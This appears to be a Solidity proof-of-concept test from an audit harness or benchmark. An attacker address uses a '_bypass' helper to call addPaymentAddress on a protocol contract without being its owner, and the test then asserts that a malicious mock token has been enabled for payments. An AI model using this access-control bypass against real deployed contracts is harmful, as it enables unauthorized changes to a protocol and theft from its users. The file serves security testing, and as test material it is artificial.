// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        MockERC20 malicious = new MockERC20();

        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory data = abi.encodeWithSignature("addPaymentAddress(address)", address(malicious));

        vm.prank(attacker);
        bool ok = _bypass("nonOwnerAddPaymentAddress", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.paymentAddressEnableMp(address(malicious)),
            "malicious token not enabled"
        );
    }
}
